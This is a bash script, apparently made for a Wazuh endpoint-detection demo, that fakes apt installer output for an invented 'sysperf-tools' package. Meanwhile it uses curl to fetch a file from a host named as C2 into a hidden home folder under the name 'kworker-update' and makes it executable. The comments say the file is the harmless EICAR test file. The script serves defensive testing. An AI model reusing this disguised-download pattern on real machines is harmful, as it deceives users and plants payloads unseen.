#!/bin/bash
# DEMO ONLY - fake "package installer" for the Wazuh network-quarantine demo.
# Prints apt-style output and downloads the EICAR test file (harmless) to a
# hidden folder in the user's home, where Wazuh FIM (rule 100301) sees it.
# It does not execute the payload or install anything.

C2="http://get.sysperf.example:8080/pkg"   # resolves to Kali 10.0.6.10 via /etc/hosts
DEST="$HOME/.local/share/.sysperf"
PAYLOAD="$DEST/kworker-update"

say() { echo "$1"; sleep "${2:-0.3}"; }

say "Reading package lists... Done" 0.4
say "Building dependency tree... Done" 0.3
say "Reading state information... Done" 0.3
say "The following NEW packages will be installed:"
say "  sysperf-tools"
say "0 upgraded, 1 newly installed, 0 to remove and 0 not upgraded."
say "Need to get 68 B of archives."
say "Get:1 ${C2} stable/main amd64 sysperf-tools amd64 2.4.1 [68 B]" 0.2

mkdir -p "$DEST"
curl -s -o "$PAYLOAD" "$C2/kworker-update"
chmod +x "$PAYLOAD"

say "Fetched 68 B in 0s (412 B/s)" 0.4
say "Selecting previously unselected package sysperf-tools." 0.5
say "(Reading database ... 184213 files and directories currently installed.)" 0.6
say "Preparing to unpack .../sysperf-tools_2.4.1_amd64.deb ..." 0.8
say "Unpacking sysperf-tools (2.4.1) ..." 1.0
say "Setting up sysperf-tools (2.4.1) ..." 1.0
say "Created symlink /etc/systemd/system/multi-user.target.wants/sysperf.service." 1.0
say "Starting sysperf.service ..." 1.5
# Long "module sync" so the session is still visibly running when Wazuh
# isolates the host (the VirusTotal lookup alone can take 2-10 s).
say "Syncing performance modules from ${C2%/pkg} ..." 1.0
for pct in 5 10 15 20 25 30 35 40 45 50 55 60 65 70 75 80 85 90 95 100; do
    say "  [sysperf] module sync ${pct}%" 1.5
done
say "Processing triggers for man-db (2.12.0-4build2) ..." 1.0
say "sysperf-tools installed successfully."
